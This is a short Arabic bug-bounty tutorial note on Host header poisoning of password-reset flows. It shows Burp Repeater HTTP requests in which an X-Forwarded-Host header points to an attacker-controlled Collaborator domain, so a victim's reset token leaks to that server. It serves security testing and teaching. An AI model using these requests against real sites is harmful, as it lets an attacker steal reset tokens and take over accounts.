> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[03-authentication-workflow/README|🔐 المصادقة والجلسات]] / [[03-authentication-workflow/04-password-reset/README|📁 04-password-reset]]

---

# 💉 تسميم ترويسة Host وسرقة رابط استعادة كلمة السر (Host Header Reset Poisoning)

> **المرحلة**: 03.4 | **الخطورة**: High / Critical | **متوسط المكافأة**: $1,500 - $5,000

---

## ⚡ خطوات الاختبار في Burp Repeater
1. اذهب لشاشة نسيت كلمة المرور واكتب بريد الضحية.
2. اعترض الطلب في Burp Repeater:
```http
POST /api/forgot-password HTTP/1.1
Host: target.com
Content-Type: application/json

{"email": "victim@company.com"}
```
3. قم بتغيير ترويسة `Host` أو أضف ترويسات مساعدة تشير إلى سيرفر خارجي تملكه (أو Burp Collaborator):
```http
POST /api/forgot-password HTTP/1.1
Host: target.com
X-Forwarded-Host: your-collaborator-id.oastify.com
Content-Type: application/json

{"email": "victim@company.com"}
```
4. أرسل الطلب.
5. تحقق من Burp Collaborator: إذا استلمت زيارة تحتوي على التوكن:
`GET /reset-password?token=secret12345`
فقد نجح التسميم، ورابط إعادة التعيين الذي وصل لإيميل الضحية أرسل التوكن السري مباشرة إلى سيرفرك!
